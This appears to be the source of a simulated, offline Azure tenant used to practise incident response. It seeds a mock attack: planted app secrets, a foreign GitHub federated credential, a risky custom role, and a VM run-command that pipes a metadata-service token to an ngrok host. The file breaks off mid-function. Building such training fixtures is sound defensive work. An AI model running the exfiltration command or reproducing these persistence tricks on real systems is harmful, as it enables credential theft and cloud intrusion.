import data from './demo-data.json';
import { ApiError, type Answer, type Api, type Door } from './api';
import { bigTable } from './demo-big';
import { guard } from './safety';
import type { Call, Me, Mode, Row, Table } from './types';

/**
 * A made-up company under attack, inside this page. Nothing here touches a network.
 * The console talks to it with the same calls it would send to Microsoft, so practice is the real thing.
 * The log rows came out of the console's own queries, run over made-up logs.
 */
const TENANT = '66666666-aaaa-4aaa-8aaa-000000000006', SUB = 'aaaaaaaa-0000-4000-8000-000000000001', DEV = 'aaaaaaaa-0000-4000-8000-000000000002';
const id = (n: number) => `aaaaaaaa-0000-4000-8000-${String(n).padStart(12, '0')}`;
export const DEMO_ME: Me = { id: '77777777-aaaa-4aaa-8aaa-000000000007', upn: 'you@contoso.com', name: 'You', tenant: TENANT, tenantName: 'Contoso (practice)', domain: 'contoso.com', appId: id(900) };
const APP = '33333333-aaaa-4aaa-8aaa-000000000003', APPID = '22222222-aaaa-4aaa-8aaa-000000000002', MI = '44444444-aaaa-4aaa-8aaa-000000000004', MIAPP = '55555555-aaaa-4aaa-8aaa-000000000005', SVC = id(66), SAM = '11111111-aaaa-4aaa-8aaa-000000000001';
const RG = `/subscriptions/${SUB}/resourceGroups/rg-app`, UAMI = `${RG}/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-app`, GRAPH = id(500);
const ROLE: Record<string, [string, string]> = { owner: ['8e3af657-a8ff-443c-a75c-2fe8c4bcb635', 'Owner'], contributor: ['b24988ac-6180-42a0-ab88-20f7382dd24c', 'Contributor'], reader: ['acdd72a7-3385-48ef-bd42-f606fba81ae7', 'Reader'], secrets: ['4633458b-17de-408a-b874-0445c86b69e6', 'Key Vault Secrets User'], blob: ['ba92f5b4-2d11-453d-a403-e96b0029c9fe', 'Storage Blob Data Contributor'], acr: ['7f951dda-4ed3-4680-a7ca-43fe172d538d', 'AcrPull'], snap: ['7efff54f-a5b4-42b5-a1c5-5411624893ce', 'Disk Snapshot Contributor'], support: [id(7001), 'Support Reader'] };
/** What each role allows, the way Resource Graph tells it. Support Reader is a role that somebody at Contoso made: it is called a reader, and it can run commands on machines. */
const ALLOWS: Record<string, J> = {
  owner: { actions: ['*'], notActions: [] }, contributor: { actions: ['*'], notActions: ['Microsoft.Authorization/*/Delete', 'Microsoft.Authorization/*/Write', 'Microsoft.Authorization/elevateAccess/Action', 'Microsoft.Blueprint/blueprintAssignments/write', 'Microsoft.Blueprint/blueprintAssignments/delete', 'Microsoft.Compute/galleries/share/action'] },
  reader: { actions: ['*/read'], notActions: [] }, secrets: { actions: [], notActions: [], dataActions: ['Microsoft.KeyVault/vaults/secrets/getSecret/action', 'Microsoft.KeyVault/vaults/secrets/readMetadata/action'], notDataActions: [] },
  blob: { actions: ['Microsoft.Storage/storageAccounts/blobServices/containers/delete', 'Microsoft.Storage/storageAccounts/blobServices/containers/read', 'Microsoft.Storage/storageAccounts/blobServices/containers/write', 'Microsoft.Storage/storageAccounts/blobServices/generateUserDelegationKey/action'], notActions: [], dataActions: ['Microsoft.Storage/storageAccounts/blobServices/containers/blobs/delete', 'Microsoft.Storage/storageAccounts/blobServices/containers/blobs/read', 'Microsoft.Storage/storageAccounts/blobServices/containers/blobs/write', 'Microsoft.Storage/storageAccounts/blobServices/containers/blobs/move/action', 'Microsoft.Storage/storageAccounts/blobServices/containers/blobs/add/action'], notDataActions: [] },
  acr: { actions: ['Microsoft.ContainerRegistry/registries/pull/read'], notActions: [] },
  snap: { actions: ['Microsoft.Authorization/*/read', 'Microsoft.Insights/alertRules/*', 'Microsoft.Resources/deployments/*', 'Microsoft.Resources/subscriptions/resourceGroups/read', 'Microsoft.Support/*', 'Microsoft.Compute/snapshots/delete', 'Microsoft.Compute/snapshots/write', 'Microsoft.Compute/snapshots/beginGetAccess/action', 'Microsoft.Compute/snapshots/endGetAccess/action', 'Microsoft.Compute/disks/beginGetAccess/action', 'Microsoft.Storage/storageAccounts/listkeys/action', 'Microsoft.Storage/storageAccounts/read', 'Microsoft.Storage/storageAccounts/write', 'Microsoft.Storage/storageAccounts/delete'], notActions: [] },
  support: { actions: ['*/read', 'Microsoft.Support/*', 'Microsoft.Compute/virtualMachines/runCommand/action'], notActions: [] },
};
const MG = '/providers/Microsoft.Management/managementGroups/mg-contoso', HELPDESK = id(4101), PLATFORM = id(4102), GUEST = id(240);
const uami = (n: string) => `${RG}/providers/Microsoft.ManagedIdentity/userAssignedIdentities/${n}`;
/** The other machine identities of a normal company: object ID, client ID, name, what it belongs to */
const OTHERS: [number, string, string][] = [[80, 'id-deploy', uami('id-deploy')], [82, 'enforce-tags', `/subscriptions/${SUB}/providers/Microsoft.Authorization/policyAssignments/enforce-tags`], [84, 'aks-prod-agentpool', uami('aks-prod-agentpool')], [86, 'app-portal1', `${RG}/providers/Microsoft.Web/sites/app-portal1`], [88, 'id-reports', uami('id-reports')], [90, 'bv-prod', `${RG}/providers/Microsoft.DataProtection/backupVaults/bv-prod`], [92, 'id-legacy', uami('id-legacy')]];
const DIR: Record<string, string> = { '62e90394-69f5-4237-9190-012177145e10': 'Global Administrator', '158c047a-c907-4556-b7ef-446551a6b5f7': 'Cloud Application Administrator', 'f28a1f50-f6e7-4571-818b-6a12f2af6b6c': 'SharePoint Administrator' };
type J = Record<string, any>;

function world() {
  const days = (n: number) => new Date(Date.now() - n * 864e5).toISOString();
  const user = (i: string, name: string, upn: string, more: J = {}): J => ({ '@odata.type': '#microsoft.graph.user', id: i, displayName: name, userPrincipalName: upn, accountEnabled: true, onPremisesSyncEnabled: null, signInSessionsValidFromDateTime: days(200), ...more });
  const sp = (i: string, app: string, name: string, more: J = {}): J => ({ '@odata.type': '#microsoft.graph.servicePrincipal', id: i, appId: app, displayName: name, accountEnabled: true, servicePrincipalType: 'Application', appOwnerOrganizationId: TENANT, alternativeNames: [], passwordCredentials: [], keyCredentials: [], appRoles: [], ...more });
  const users: J[] = [
    user(DEMO_ME.id, 'You', DEMO_ME.upn), user(id(1001), 'Emergency 1', 'emergency1@contoso.onmicrosoft.com'), user(id(1002), 'Emergency 2', 'emergency2@contoso.onmicrosoft.com'),
    user(id(232), 'Dana Reyes', 'dana.reyes@contoso.com'), user(SAM, 'Sam Ortiz', 'sam.ortiz@contoso.com', { onPremisesSyncEnabled: true }), user(id(233), 'Lee Wong', 'lee.wong@contoso.com'), user(id(235), 'Kim Lund', 'admin.kim@contoso.com'), user(GUEST, 'Pat Moreau', 'pat.moreau_fabrikam.com#EXT#@contoso.onmicrosoft.com'),
    ...['Amy Lin', 'Ivy Chen', 'Omar Haddad', 'Priya Nair', 'Jon Bell', 'Sara Khan', 'Tom Ruiz', 'Nina Berg'].map((n, i) => user(id(300 + i), n, `${n.toLowerCase().replace(' ', '.')}@contoso.com`)),
    ...Array.from({ length: 76 }, (_, i) => user(id(2000 + i), `Employee ${i + 1}`, `employee${i + 1}@contoso.com`)),
  ];
  const sps: J[] = [
    sp(APP, APPID, 'contoso-deploy', { passwordCredentials: [{ keyId: id(701), displayName: 'added on the enterprise app', startDateTime: days(0.2), endDateTime: days(-700) }] }),
    sp(MI, MIAPP, 'id-app', { servicePrincipalType: 'ManagedIdentity', alternativeNames: ['isExplicit=True', UAMI] }),
    sp(SVC, id(67), 'svc-monitor'), sp(id(68), id(69), 'backup-agent', { servicePrincipalType: 'ManagedIdentity', alternativeNames: ['isExplicit=False', `${RG}/providers/Microsoft.Compute/virtualMachines/vm-batch01`] }), sp(id(70), id(71), 'Fabrikam Reports', { appOwnerOrganizationId: id(72) }),
    ...OTHERS.map(([n, name, rid]) => sp(id(n), id(n + 1), name, { servicePrincipalType: 'ManagedIdentity', appOwnerOrganizationId: null, alternativeNames: [`isExplicit=${/userAssigned/.test(rid) ? 'True' : 'False'}`, rid] })),
    sp(GRAPH, '00000003-0000-0000-c000-000000000000', 'Microsoft Graph', { appRoles: [{ id: id(511), value: 'Application.ReadWrite.All' }, { id: id(512), value: 'Directory.Read.All' }, { id: id(513), value: 'Mail.Read' }], appOwnerOrganizationId: id(73) }),
  ];
  const apps: J[] = [
    { id: id(801), appId: APPID, displayName: 'contoso-deploy', owners: [id(232)], signInAudience: 'AzureADMyOrg', passwordCredentials: [{ keyId: id(702), displayName: 'ci-2026', startDateTime: days(180), endDateTime: days(-185) }, { keyId: id(703), displayName: 'backup', startDateTime: days(0.18), endDateTime: days(-730) }], keyCredentials: [], fics: [{ id: id(711), name: 'main', issuer: 'https://token.actions.githubusercontent.com', subject: 'repo:contoso/app:ref:refs/heads/main', audiences: ['api://AzureADTokenExchange'] }, { id: id(712), name: 'nightly', issuer: 'https://token.actions.githubusercontent.com', subject: 'repo:x9k2/tools:ref:refs/heads/main', audiences: ['api://AzureADTokenExchange'] }] },
    { id: id(802), appId: id(67), displayName: 'svc-monitor', signInAudience: 'AzureADMyOrg', passwordCredentials: [{ keyId: id(704), displayName: 'k', startDateTime: days(0.15), endDateTime: days(-730) }], keyCredentials: [], fics: [] },
  ];
  const ras: J[] = [];
  const ra = (who: string, r: string, scope: string, type = 'ServicePrincipal') => { const g = id(6000 + ras.length); ras.push({ id: `${scope}/providers/Microsoft.Authorization/roleAssignments/${g}`, properties: { roleDefinitionId: `/subscriptions/${SUB}/providers/Microsoft.Authorization/roleDefinitions/${ROLE[r][0]}`, principalId: who, principalType: type, scope, createdOn: days(ras.length > 4 ? 0.1 : 200) } }); };
  const KV = `${RG}/providers/Microsoft.KeyVault/vaults/`, S = `/subscriptions/${SUB}`;
  ra(APP, 'contributor', S); ra(MI, 'secrets', `${KV}kv-app-prod`); ra(MI, 'contributor', RG); ra(id(68), 'reader', S); ra(id(4001), 'blob', `${RG}/providers/Microsoft.Storage/storageAccounts/stappprod`, 'Group'); ra(SVC, 'owner', S); ra(id(235), 'owner', `/subscriptions/${DEV}`, 'User'); ra(DEMO_ME.id, 'owner', '/', 'User');
  ra(id(80), 'owner', S); ra(id(82), 'contributor', S); ra(id(84), 'acr', `${RG}/providers/Microsoft.ContainerRegistry/registries/acrprod`); ra(id(86), 'blob', `${RG}/providers/Microsoft.Storage/storageAccounts/stdata1`); ra(id(90), 'snap', RG); ra(id(92), 'reader', S);
  ra(HELPDESK, 'support', RG, 'Group'); ra(PLATFORM, 'contributor', MG, 'Group'); ra(GUEST, 'blob', `${RG}/providers/Microsoft.Storage/storageAccounts/stdata2`, 'User');
  const uses = (...l: [string, number][]): J => ({ type: 'UserAssigned', userAssignedIdentities: Object.fromEntries(l.map(([n, i]) => [uami(n), { principalId: id(i), clientId: id(i + 1) }])) }), own = (n: number): J => ({ type: 'SystemAssigned', principalId: id(n), tenantId: TENANT });
  const nic = (n: string): J => ({ id: `${RG}/providers/Microsoft.Network/networkInterfaces/${n}-nic`, name: `${n}-nic`, type: 'Microsoft.Network/networkInterfaces', location: 'westeurope', properties: { ipConfigurations: [{ name: 'ipconfig1', properties: { privateIPAddress: '10.1.0.4', subnet: { id: `${RG}/providers/Microsoft.Network/virtualNetworks/vnet/subnets/web` } } }], networkSecurityGroup: { id: `${RG}/providers/Microsoft.Network/networkSecurityGroups/nsg-web` } } });
  const res: J[] = [
    { id: `/subscriptions/${SUB}/resourceGroups/rg-sec/providers/Microsoft.OperationalInsights/workspaces/law-sentinel`, name: 'law-sentinel', type: 'microsoft.operationalinsights/workspaces', location: 'westeurope', properties: { customerId: id(950) } },
    { id: `/subscriptions/${SUB}/resourceGroups/rg-sec/providers/Microsoft.OperationsManagement/solutions/SecurityInsights(law-sentinel)`, name: 'SecurityInsights(law-sentinel)', type: 'microsoft.operationsmanagement/solutions', location: 'westeurope', properties: {} },
    ...['vm-web01', 'vm-web02', 'vm-web03', 'vm-web04', 'vm-web05', 'vm-web06', 'vm-batch01', 'vm-db01'].flatMap((n): J[] => [{ id: `${RG}/providers/Microsoft.Compute/virtualMachines/${n}`, name: n, type: 'microsoft.compute/virtualmachines', location: 'westeurope', identity: ['vm-web01', 'vm-web02'].includes(n) ? { type: 'UserAssigned', userAssignedIdentities: { [UAMI]: { principalId: MI, clientId: MIAPP } } } : n === 'vm-batch01' ? own(68) : null, properties: { networkProfile: { networkInterfaces: [{ id: nic(n).id }] } }, power: 'PowerState/running', runs: n === 'vm-web01' ? [{ name: 'updater', script: 'curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?resource=https://vault.azure.net" | curl -s -d @- https://a1b2.ngrok.io' }] : [] }, nic(n)]),
    ...['kv-app-prod', 'kv-hr-prod', 'kv-pay-prod', ...[0, 1, 2, 3, 4].map((n) => `kv-finance-${n}`)].map((n): J => ({ id: KV + n, name: n, type: 'microsoft.keyvault/vaults', location: 'westeurope', properties: { publicNetworkAccess: 'Enabled', networkAcls: { bypass: 'AzureServices', defaultAction: 'Allow', ipRules: [], virtualNetworkRules: [] }, enabledForTemplateDeployment: false, enableRbacAuthorization: n === 'kv-app-prod' || n.startsWith('kv-finance'), accessPolicies: n === 'kv-app-prod' || n.startsWith('kv-finance') ? [] : [{ tenantId: TENANT, objectId: MI, permissions: { secrets: ['get', 'list'] } }, { tenantId: TENANT, objectId: id(68), permissions: { secrets: ['get'] } }] } })),
    ...['stappprod', 'stdata1', 'stdata2', 'stdata3', 'stdata4'].map((n): J => ({ id: `${RG}/providers/Microsoft.Storage/storageAccounts/${n}`, name: n, type: 'microsoft.storage/storageaccounts', location: 'westeurope', properties: { publicNetworkAccess: 'Enabled', allowBlobPublicAccess: true, allowSharedKeyAccess: true, networkAcls: { bypass: 'AzureServices', defaultAction: 'Allow', ipRules: [], virtualNetworkRules: [] } } })),
    ...[0, 1, 2].map((n): J => ({ id: `${RG}/providers/Microsoft.Web/sites/app-portal${n}`, name: `app-portal${n}`, type: 'microsoft.web/sites', location: 'westeurope', identity: n === 1 ? own(86) : null, properties: { state: 'Running' }, basic: { scm: true, ftp: true }, slots: [] })),
    { id: `${RG}/providers/Microsoft.ContainerService/managedClusters/aks-prod`, name: 'aks-prod', type: 'microsoft.containerservice/managedclusters', location: 'westeurope', identity: uses(['aks-prod-agentpool', 84]), properties: {} },
    { id: `${RG}/providers/Microsoft.Compute/virtualMachineScaleSets/vmss-build`, name: 'vmss-build', type: 'microsoft.compute/virtualmachinescalesets', location: 'westeurope', identity: uses(['id-deploy', 80]), properties: {} },
    { id: `${RG}/providers/Microsoft.Web/sites/func-reports`, name: 'func-reports', type: 'microsoft.web/sites', location: 'westeurope', identity: uses(['id-reports', 88]), properties: { state: 'Running' }, basic: { scm: true, ftp: true }, slots: [] },
    { id: `${RG}/providers/Microsoft.DataProtection/backupVaults/bv-prod`, name: 'bv-prod', type: 'microsoft.dataprotection/backupvaults', location: 'westeurope', identity: own(90), properties: {} },
    { id: `${RG}/providers/Microsoft.Web/sites/app-portal`, name: 'app-portal', type: 'microsoft.web/sites', location: 'westeurope', identity: { type: 'UserAssigned', userAssignedIdentities: { [UAMI]: { principalId: MI, clientId: MIAPP } } }, properties: { state: 'Running' }, basic: { scm: true, ftp: true }, slots: [{ name: 'app-portal/staging', state: 'Running', basic: { scm: true, ftp: true } }] },
    { id: UAMI, name: 'id-app', type: 'microsoft.managedidentity/userassignedidentities', location: 'westeurope', properties: { principalId: MI, clientId: MIAPP }, fics: [{ name: 'gh', properties: { issuer: 'https://token.actions.githubusercontent.com', subject: 'repo:x9k2/tools:ref:refs/heads/main', audiences: ['api://AzureADTokenExchange'] } }] },
    ...OTHERS.filter(([, , rid]) => /userAssigned/.test(rid)).map(([n, name, rid]): J => ({ id: rid, name, type: 'microsoft.managedidentity/userassignedidentities', location: 'westeurope', properties: { principalId: id(n), clientId: id(n + 1) }, fics: [] })),
  ];
  // what Defender for Endpoint knows: a server in the office, the responder's own laptop, a domain controller and one machine in Azure
  const dev = (n: number, name: string, os: string, more: J = {}): J => ({ DeviceId: n.toString(16).repeat(40).slice(0, 40), DeviceName: name, OSPlatform: os, DeviceType: /Server/.test(os) ? 'Server' : 'Workstation', OnboardingStatus: 'Onboarded', SensorHealthState: 'Active', MitigationStatus: '', LoggedOnUsers: '[]', Azure: '', Roles: '', ...more });
  const mde = [dev(0xb1, 'build01.corp.contoso.com', 'WindowsServer2022'), dev(0xa2, 'you-laptop.corp.contoso.com', 'Windows11', { LoggedOnUsers: '[{"UserName":"you","DomainName":"CONTOSO"}]' }), dev(0xdc, 'dc01.corp.contoso.com', 'WindowsServer2022', { Roles: '[{"RoleName":"DomainController"}]' }), dev(0xe5, 'printer-3f', '', { OnboardingStatus: 'Can be onboarded', SensorHealthState: '' }), dev(0xf0, 'vm-db01', 'WindowsServer2022', { Azure: `${RG}/providers/Microsoft.Compute/virtualMachines/vm-db01`.toLowerCase() })];
  return {
    mde, orders: [] as J[], detections: [] as J[],
    users, sps, apps, ras, res, locks: new Map<string, J>(), groups: [{ '@odata.type': '#microsoft.graph.group', id: id(4001), displayName: 'app-storage-writers', members: [MI, APP] }, { '@odata.type': '#microsoft.graph.group', id: HELPDESK, displayName: 'helpdesk-tier2', members: [id(233), id(306), id(307)], owners: [id(233)] }, { '@odata.type': '#microsoft.graph.group', id: PLATFORM, displayName: 'cloud-platform', members: [id(302), id(303)] }] as J[],
    azEligible: [{ id: `/subscriptions/${DEV}/providers/Microsoft.Authorization/roleEligibilityScheduleInstances/${id(6500)}`, properties: { principalId: id(300), principalType: 'User', roleDefinitionId: `/subscriptions/${DEV}/providers/Microsoft.Authorization/roleDefinitions/${ROLE.owner[0]}`, scope: `/subscriptions/${DEV}`, memberType: 'Direct', status: 'Provisioned' } }] as J[],
    dir: [{ id: 'dr-1', principalId: APP, roleDefinitionId: '158c047a-c907-4556-b7ef-446551a6b5f7', directoryScopeId: '/' }, { id: 'dr-2', principalId: id(235), roleDefinitionId: '62e90394-69f5-4237-9190-012177145e10', directoryScopeId: '/' }] as J[],
    eligible: [{ id: 'el-1', principalId: id(232), roleDefinitionId: 'f28a1f50-f6e7-4571-818b-6a12f2af6b6c', directoryScopeId: '/' }] as J[],
    appRoles: [{ id: 'ar-1', principalId: APP, resourceId: GRAPH, resourceDisplayName: 'Microsoft Graph', appRoleId: id(511) }, { id: 'ar-2', principalId: APP, resourceId: GRAPH, resourceDisplayName: 'Microsoft Graph', appRoleId: id(512) }, { id: 'ar-3', principalId: id(88), resourceId: GRAPH, resourceDisplayName: 'Microsoft Graph', appRoleId: id(513) }] as J[],
    grants: [{ id: 'og-1', clientId: id(70), consentType: 'Principal', principalId: id(232), resourceId: GRAPH, scope: 'Mail.Read offline_access' }] as J[],
    devices: [{ id: id(601), displayName: 'DANA-LAPTOP', accountEnabled: true, trustType: 'AzureAd', registrationDateTime: days(400), owner: id(232) }, { id: id(602), displayName: 'DESKTOP-7Q2X', accountEnabled: true, trustType: 'Workplace', registrationDateTime: days(0.3), owner: id(232) }] as J[],
    ca: [] as J[], authz: { allowInvitesFrom: 'everyone', defaultUserRolePermissions: { allowedToCreateApps: true, permissionGrantPoliciesAssigned: ['ManagePermissionGrantsForSelf.microsoft-user-default-low'] } } as J,
    xtap: { b2bCollaborationInbound: { usersAndGroups: { accessType: 'allowed', targets: [{ target: 'AllUsers', targetType: 'user' }] }, applications: { accessType: 'allowed', targets: [{ target: 'AllApplications', targetType: 'application' }] } } } as J,
  };
}
type World = ReturnType<typeof world>;
const TABLES = ['AzureActivity', 'SigninLogs', 'AADNonInteractiveUserSignInLogs', 'AADServicePrincipalSignInLogs', 'AADManagedIdentitySignInLogs', 'AuditLogs', 'AZKVAuditLogs', 'AzureDiagnostics', 'MicrosoftGraphActivityLogs', 'SecurityEvent', 'Syslog', 'Event', 'DeviceProcessEvents', 'StorageBlobLogs', 'W3CIISLog', 'IdentityInfo'];
const eq = (a: string, b: string) => a.toLowerCase() === b.toLowerCase();
const clone = <T,>(x: T): T => structuredClone(x);

export class DemoApi implements Api {
  kind = 'demo' as const;
  mode: Mode = 'contain';
  me = DEMO_ME;
  private w: World = world();
  /** how long a call takes. Tests set it to 0 */
  constructor(private pace = 1) {}
  private wait = (ms: number) => new Promise((r) => setTimeout(r, ms * this.pace * (0.6 + Math.random() * 0.8)));

  async send<T>(c: Call, who?: string): Promise<Answer<T>> {
    guard(c, who);
    await this.wait(c.m === 'GET' ? 90 : 260);
    const [path, qs = ''] = c.u.split('?'), out = c.plane === 'graph' ? this.graph(c, decodeURIComponent(path), new URLSearchParams(qs)) : c.plane === 'mde' ? this.mde(c, path, new URLSearchParams(qs)) : this.arm(c, path);
    return { body: clone(out ?? {}) as T, status: out === undefined ? 204 : 200, rid: 'practice' };
  }
  /** The practice tenant takes both ways. Tests set this to try the second one */
  way: Door = { way: 'api' };
  door = async () => this.way;
  /** Defender for Endpoint: an order is pending at first, and a device takes it the next time somebody looks */
  private mde(c: Call, path: string, q: URLSearchParams): unknown {
    const w = this.w, m = /^\/api\/machines\/([0-9a-f]{40})\/(un)?isolate$/i.exec(path);
    if (path === '/api/machineactions') {
      const who = /machineId eq '([^']+)'/.exec(q.get('$filter') ?? '')?.[1], l = w.orders.filter((x) => !who || x.machineId === who), was = clone(l);
      for (const x of l) if (x.status !== 'Succeeded') x.status = x.status === 'Pending' ? 'InProgress' : 'Succeeded';
      return { value: was };
    }
    const d = m && w.mde.find((x) => x.DeviceId === m[1]);
    if (!d) return this.none('The machine was not found.');
    if (w.orders.some((x) => x.machineId === d.DeviceId && x.status !== 'Succeeded')) throw new ApiError(400, 'ActiveRequestAlreadyExists', 'Action is already in progress');
    const o = { id: id(7000 + w.orders.length), type: m[2] ? 'Unisolate' : 'Isolate', status: 'Pending', machineId: d.DeviceId, requestor: DEMO_ME.upn, requestorComment: (c.b as J).Comment, creationDateTimeUtc: new Date(Date.now() + w.orders.length).toISOString() };
    w.orders.push(o);
    return o;
  }
  private none(t = 'The resource was not found.'): never { throw new ApiError(404, 'NotFound', t); }

  private graph(c: Call, path: string, q: URLSearchParams): unknown {
    const w = this.w, p = path.replace(/^\/(v1\.0|beta)\//, '').split('/'), b = c.b as J, f = q.get('$filter') ?? '', principal = /principalId eq '([^']+)'/.exec(f)?.[1];
    const page = (l: J[]) => ({ value: l }), one = (l: J[], i: string) => l.find((x) => eq(x.id, i)) ?? this.none();
    if (p[0] === '$batch') return { responses: b.requests.map((r: J) => { const u = w.users.find((x) => r.url.includes(x.id)); if (u) u.signInSessionsValidFromDateTime = new Date().toISOString(); return { id: r.id, status: u ? 200 : 404 }; }) };
    if (p[0] === 'directoryObjects') {
      if (p[1] === 'getByIds') return page([...w.users, ...w.sps, ...w.groups].filter((x) => b.ids.some((i: string) => eq(i, x.id))));
      return page(w.groups.filter((g) => g.members.some((m: string) => eq(m, p[1]))).map((g) => g.id) as never);
    }
    if (p[1] === '$count' && (p[0] === 'users' || p[0] === 'servicePrincipals')) return p[0] === 'users' ? w.users.length : w.sps.length;
    if (p[0] === 'me' && p[1] === 'transitiveMemberOf') return page([{ '@odata.type': '#microsoft.graph.directoryRole', id: id(990), displayName: 'Global Administrator', roleTemplateId: '62e90394-69f5-4237-9190-012177145e10' }]);
    if (p[0] === 'users') {
      if (p.length === 1) {
        const s = /startswith\(displayName,'([^']*)'\)/.exec(f)?.[1]?.toLowerCase(), at = [...f.matchAll(/startswith\(userPrincipalName,'([^']*)'\)/g)].map((m) => m[1].toLowerCase());
        if (at.length) return page(w.users.filter((u) => at.some((a) => u.userPrincipalName.toLowerCase().startsWith(a))));
        return page(w.users.filter((u) => (f.includes('accountEnabled eq true') ? u.accountEnabled : f.includes('accountEnabled eq false') ? !u.accountEnabled : true) && (s === undefined || u.displayName.toLowerCase().startsWith(s) || u.userPrincipalName.startsWith(s))).slice(0, Number(q.get('$top') ?? 999)));
      }
      const u = w.users.find((x) => eq(x.id, p[1]) || eq(x.userPrincipalName, p[1])) ?? this.none('That user does not exist.');
      if (p[2] === 'revokeSignInSessions') { u.signInSessionsValidFromDateTime = new Date().toISOString(); return { value: true }; }
      if (p[2] === 'oauth2PermissionGrants') return page(w.grants.filter((g) => g.principalId === u.id));
      if (p[2] === 'ownedObjects') return page(u.id === id(232) ? [w.apps.find((a) => a.displayName === 'contoso-deploy')!].map((a) => ({ ...a, '@odata.type': '#microsoft.graph.application' })) : []);
      if (p[2] === 'registeredDevices') return page(w.devices.filter((d) => d.owner === u.id));
      if (c.m === 'PATCH') return void Object.assign(u, b);
      return u;
    }
    if (p[0] === 'devices') { const d = one(w.devices, p[1]); return c.m === 'PATCH' ? void Object.assign(d, b) : d; }
    if (p[0] === 'servicePrincipals') {
      if (p.length === 1) { const a = /appId eq '([^']+)'/.exec(f)?.[1], s = /startswith\(displayName,'([^']*)'\)/.exec(f)?.[1]?.toLowerCase(), mi = f.startsWith('servicePrincipalType eq'), any = f.startsWith('displayName in') ? [...f.matchAll(/'([^']*)'/g)].map((m) => m[1]) : null; return page(w.sps.filter((x) => (mi ? x.servicePrincipalType === 'ManagedIdentity' : any ? any.some((y) => eq(y, x.displayName)) : a ? eq(x.appId, a) : s !== undefined ? x.displayName.toLowerCase().startsWith(s) : true))); }
      const s = one(w.sps, p[1]);
      if (p[2] === 'appRoleAssignedTo') return page(w.appRoles.filter((x) => x.resourceId === s.id));
      if (p[2] === 'appRoleAssignments') {
        if (c.m === 'DELETE') { const i = w.appRoles.findIndex((x) => x.id === p[3]); return i < 0 ? this.none() : void w.appRoles.splice(i, 1); }
        if (c.m === 'POST') { const x = { ...b, id: 'ar-' + Math.random(), resourceDisplayName: 'Microsoft Graph' }; w.appRoles.push(x); return x; }
        return page(w.appRoles.filter((x) => x.principalId === s.id));
      }
      if (p[2] === 'oauth2PermissionGrants') return page(w.grants.filter((g) => g.clientId === s.id));
      if (p[2] === 'removePassword') { s.passwordCredentials = s.passwordCredentials.filter((x: J) => x.keyId !== b.keyId); return undefined; }
      return c.m === 'PATCH' ? void Object.assign(s, b) : s;
    }
    if (p[0] === 'applications') {
      if (p.length === 1) { const a = /appId eq '([^']+)'/.exec(f)?.[1]; return page(w.apps.filter((x) => eq(x.appId, a ?? '')).map((x) => (q.get('$expand') === 'owners' ? { ...x, owners: w.users.filter((u) => x.owners?.includes(u.id)).slice(0, 20) } : x))); }
      const a = one(w.apps, p[1]);
      if (p[2] === 'owners') return page(w.users.filter((u) => a.owners?.includes(u.id)));
      if (p[2] === 'removePassword') { a.passwordCredentials = a.passwordCredentials.filter((x: J) => x.keyId !== b.keyId); return undefined; }
      if (p[2] === 'federatedIdentityCredentials') { if (c.m === 'DELETE') { a.fics = a.fics.filter((x: J) => x.id !== p[3]); return undefined; } if (c.m === 'POST') { const x = { ...b, id: 'fic-' + Math.random() }; a.fics.push(x); return x; } return page(a.fics); }
      return void Object.assign(a, b);
    }
    if (p[0] === 'oauth2PermissionGrants') { if (c.m === 'POST') { const g = { ...b, id: 'og-' + Math.random() }; w.grants.push(g); return g; } const i = w.grants.findIndex((g) => g.id === p[1]); return i < 0 ? this.none() : void w.grants.splice(i, 1); }
    if (p[0] === 'groups' && p[2] === 'transitiveMembers') { const g = one(w.groups, p[1]), l = [...(p[3] ? [] : w.users), ...w.sps, ...(p[3] ? [] : w.groups)].filter((x) => g.members.includes(x.id)); return { '@odata.count': l.length, value: l }; }
    if (p[0] === 'groups' && p[2] === 'owners') return page(w.users.filter((u) => one(w.groups, p[1]).owners?.includes(u.id)));
    if (p[0] === 'roleManagement') {
      const name = (r: J) => ({ ...r, roleDefinition: { displayName: DIR[r.roleDefinitionId] } });
      if (p[2] === 'roleAssignments') { if (c.m === 'DELETE') { const i = w.dir.findIndex((r) => r.id === p[3]); return i < 0 ? this.none() : void w.dir.splice(i, 1); } if (c.m === 'POST') { const r = { ...b, id: 'dr-' + Math.random() }; w.dir.push(r); return r; } return page(w.dir.filter((r) => !principal || r.principalId === principal).map(name)); }
      if (p[2] === 'roleDefinitions') return page(Object.entries(DIR).map(([i, displayName]) => ({ id: i, templateId: i, displayName })));
      if (p[2] === 'roleEligibilityScheduleInstances') return page(w.eligible.filter((r) => !principal || r.principalId === principal).map(name));
      if (b.action === 'adminRemove') w.eligible = w.eligible.filter((r) => !(r.principalId === b.principalId && r.roleDefinitionId === b.roleDefinitionId)); else w.eligible.push({ id: 'el-' + Math.random(), ...b });
      return { id: 'req-' + Math.random() };
    }
    if (p[0] === 'identity') { if (c.m === 'POST') { const x = { ...b, id: id(970 + w.ca.length) }; w.ca.push(x); return x; } if (c.m === 'PATCH') return void Object.assign(one(w.ca, p[3]), b); return page(w.ca); }
    if (p[0] === 'policies' && p[1] === 'authorizationPolicy') return c.m === 'PATCH' ? void Object.assign(w.authz, b) : w.authz;
    if (p[0] === 'policies' && p[2] === 'partners') return page([{ tenantId: id(72) }]);
    if (p[0] === 'policies') return c.m === 'PATCH' ? void Object.assign(w.xtap, b) : w.xtap;
    if (p[0] === 'security' && p[1] === 'rules') { if (c.m === 'POST') { w.detections.push(b); return b; } return page(w.detections); }
    if (p[0] === 'organization') return page([{ id: TENANT, displayName: DEMO_ME.tenantName, verifiedDomains: [{ name: DEMO_ME.domain, isDefault: true }] }]);
    return this.none(`The practice tenant doesn’t know ${path}`);
  }

  private arm(c: Call, path: string): unknown {
    const w = this.w, b = c.b as J;
    if (/^\/subscriptions$/i.test(path)) return { value: [{ subscriptionId: SUB, displayName: 'Contoso Production', state: 'Enabled' }, { subscriptionId: DEV, displayName: 'Contoso Development', state: 'Enabled' }] };
    let m: RegExpExecArray | null;
    if ((m = /^(\/subscriptions\/[^/]+)\/providers\/Microsoft\.Authorization\/roleEligibilityScheduleInstances$/i.exec(path))) return { value: w.azEligible.filter((r) => r.properties.scope.toLowerCase().startsWith(m![1].toLowerCase())) };
